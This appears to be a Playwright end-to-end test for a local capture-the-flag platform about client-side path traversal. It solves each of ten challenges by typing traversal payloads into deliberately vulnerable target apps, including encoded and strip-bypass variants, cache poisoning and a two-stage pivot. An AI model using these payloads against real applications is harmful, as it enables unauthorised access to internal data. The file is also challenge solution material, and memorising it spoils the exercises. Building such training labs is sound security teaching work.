'use strict';
// Target-application end-to-end test (Playwright + system Chromium).
// This proves each flag is reachable by INTERACTING WITH THE REAL APP UI:
// we open each target application, type into ITS controls (the value a player
// would supply), let the APP construct and send the request, and read the flag
// out of the app's own rendered output — exactly the discovery-by-using-the-app
// the brief requires. No platform API is called directly for the exploit step.

const { chromium } = require('playwright');
const BASE = process.env.BASE || 'http://localhost:3000';
const CHROME = '/opt/pw-browsers/chromium-1194/chrome-linux/chrome';

let pass = 0, fail = 0;
const ok = (n, c, x) => { if (c) { pass++; console.log('  PASS', n); } else { fail++; console.log('  FAIL', n, x !== undefined ? JSON.stringify(x).slice(0, 220) : ''); } };
const flagRe = /CSPT\{[^}]+\}/;

(async () => {
  const browser = await chromium.launch({ executablePath: CHROME, args: ['--no-sandbox'] });
  const page = await browser.newPage();
  const captured = {};
  page.on('pageerror', (e) => { fail++; console.log('  FAIL target page JS error:', e.message); });

  // ---- Helpdesk: ticket viewer (hd-1) ----
  console.log('\n[Target: Helpdesk]');
  await page.goto(BASE + '/targets/helpdesk/', { waitUntil: 'domcontentloaded' });
  await page.fill('#tid', '../config/internal');
  await page.click('#tgo');
  await page.waitForFunction(() => /CSPT\{|error/.test(document.getElementById('tout').textContent), { timeout: 6000 });
  let t = await page.textContent('#tout');
  captured['hd-1'] = (t.match(flagRe) || [])[0];
  ok('hd-1 flag via ticket viewer UI', !!captured['hd-1'], { out: t.slice(0, 80) });

  // Helpdesk: KB search (hd-2) — literal ../ is rejected by the app's guard; encoded passes
  await page.fill('#sq', '..%2f..%2faudit%2fsecret');
  await page.click('#sgo');
  await page.waitForFunction(() => /CSPT\{|error|results/.test(document.getElementById('sout').textContent), { timeout: 6000 });
  t = await page.textContent('#sout');
  captured['hd-2'] = (t.match(flagRe) || [])[0];
  ok('hd-2 flag via KB search UI', !!captured['hd-2'], { out: t.slice(0, 80) });

  // Helpdesk: release notes (hd-3) — single-pass strip bypass
  await page.fill('#nslug', '....//....//admin//notes');
  await page.click('#ngo');
  await page.waitForFunction(() => {
    const x = document.getElementById('nout').textContent;
    return /CSPT\{/.test(x) || /"area"|"error"|"slug"/.test(x);
  }, { timeout: 8000 });
  t = await page.textContent('#nout');
  captured['hd-3'] = (t.match(flagRe) || [])[0];
  ok('hd-3 flag via release notes UI', !!captured['hd-3'], { out: t.slice(0, 80) });

  // ---- ShopFront ----
  console.log('\n[Target: ShopFront]');
  await page.goto(BASE + '/targets/shopfront/', { waitUntil: 'domcontentloaded' });
  // sf-1: product reviews -> internal order
  await page.fill('#pid', '../internal/orders/1001');
  await page.click('#pgo');
  await page.waitForFunction(() => /CSPT\{/.test(document.getElementById('review').textContent), { timeout: 6000 });
  t = await page.textContent('#review');
  captured['sf-1'] = (t.match(flagRe) || [])[0];
  ok('sf-1 flag via product review UI', !!captured['sf-1'], { out: t.slice(0, 80) });

  // sf-2: the review renderer writes fetched body to innerHTML; the app's own sink fires
  await page.fill('#pid', '../internal/draft/preview');
  await page.click('#pgo');
  await page.waitForFunction(() => /render event: CSPT\{/.test(document.getElementById('praw').textContent), { timeout: 6000 });
  t = await page.textContent('#praw');
  captured['sf-2'] = (t.match(flagRe) || [])[0];
  ok('sf-2 flag via review renderer sink (in-app XSS)', !!captured['sf-2'], { out: t.slice(0, 80) });

  // sf-3: avatar proxy -> internal session rotate
  await page.fill('#apath', '../../internal/session/rotate/1001');
  await page.click('#ago');
  await page.waitForFunction(() => /CSPT\{|error/.test(document.getElementById('aout').textContent), { timeout: 6000 });
  t = await page.textContent('#aout');
  captured['sf-3'] = (t.match(flagRe) || [])[0];
  ok('sf-3 flag via avatar proxy UI', !!captured['sf-3'], { out: t.slice(0, 80) });

  // ---- MetricsHub (mh-1) ----
  console.log('\n[Target: MetricsHub]');
  await page.goto(BASE + '/targets/metricshub/', { waitUntil: 'domcontentloaded' });
  await page.fill('#wname', '../internal/metadata/latest');
  await page.click('#wgo');
  await page.waitForFunction(() => /CSPT\{|error/.test(document.getElementById('wout').textContent), { timeout: 6000 });
  t = await page.textContent('#wout');
  captured['mh-1'] = (t.match(flagRe) || [])[0];
  ok('mh-1 flag via widget loader UI', !!captured['mh-1'], { out: t.slice(0, 80) });

  // ---- CDN Edge (cdn-1) ----
  console.log('\n[Target: CDN Edge]');
  await page.goto(BASE + '/targets/cdnedge/', { waitUntil: 'domcontentloaded' });
  // Poison: use the advanced request box to send a path that resolves to private,
  // keeping ?key=banner (the app's own caching parameter).
  await page.fill('#rpath', '/api/cache/asset/public/banner/../../private/report?key=banner');
  await page.click('#rgo');
  await page.waitForTimeout(400);
  // Read back the public asset via the normal preview control.
  await page.fill('#aname', 'banner');
  await page.click('#ago');
  await page.waitForFunction(() => /CSPT\{|servedFrom/.test(document.getElementById('aout').textContent), { timeout: 6000 });
  t = await page.textContent('#aout');
  captured['cdn-1'] = (t.match(flagRe) || [])[0];
  ok('cdn-1 flag via cache console UI (poison+read)', !!captured['cdn-1'], { out: t.slice(0, 100) });

  // ---- BankPortal (bp-1) ----
  console.log('\n[Target: BankPortal]');
  await page.goto(BASE + '/targets/bankportal/', { waitUntil: 'domcontentloaded' });
  // Use the advanced "custom section" override to traverse the POST target.
  await page.fill('#custom', '../internal/transfer/confirm');
  await page.click('#save');
  await page.waitForFunction(() => /CSPT\{|error|confirmed/.test(document.getElementById('out').textContent), { timeout: 6000 });
  t = await page.textContent('#out');
  captured['bp-1'] = (t.match(flagRe) || [])[0];
  ok('bp-1 flag via settings save UI (POST)', !!captured['bp-1'], { out: t.slice(0, 100) });

  // ---- Gateway (gw-1) ----
  console.log('\n[Target: Gateway]');
  await page.goto(BASE + '/targets/gateway/', { waitUntil: 'domcontentloaded' });
  // Stage 1: discover the registry
  await page.fill('#route', '../internal/services');
  await page.click('#go');
  await page.waitForFunction(() => {
    const x = document.getElementById('out').textContent;
    return /"services"/.test(x) || /"error"/.test(x);
  }, { timeout: 8000 });
  let reg = await page.textContent('#out');
  ok('gw-1 stage1 registry listed via UI', /vault/.test(reg), { out: reg.slice(0, 100) });
  // Stage 2: pivot to vault using the discovered path
  await page.fill('#route', '../internal/services/vault');
  await page.click('#go');
  await page.waitForFunction(() => /CSPT\{|error/.test(document.getElementById('out').textContent), { timeout: 6000 });
  t = await page.textContent('#out');
  captured['gw-1'] = (t.match(flagRe) || [])[0];
  ok('gw-1 flag via gateway UI (discover+pivot)', !!captured['gw-1'], { out: t.slice(0, 100) });

  // ---- All ten distinct ----
  const flags = Object.values(captured).filter(Boolean);
  ok('all 10 flags captured through target UIs', flags.length === 10, { got: flags.length });
  ok('all 10 flags distinct', new Set(flags).size === 10, { distinct: new Set(flags).size });

  await browser.close();
  console.log(`\nRESULT: ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})().catch((e) => { console.log('HARNESS ERROR', e.stack || e); process.exit(2); });
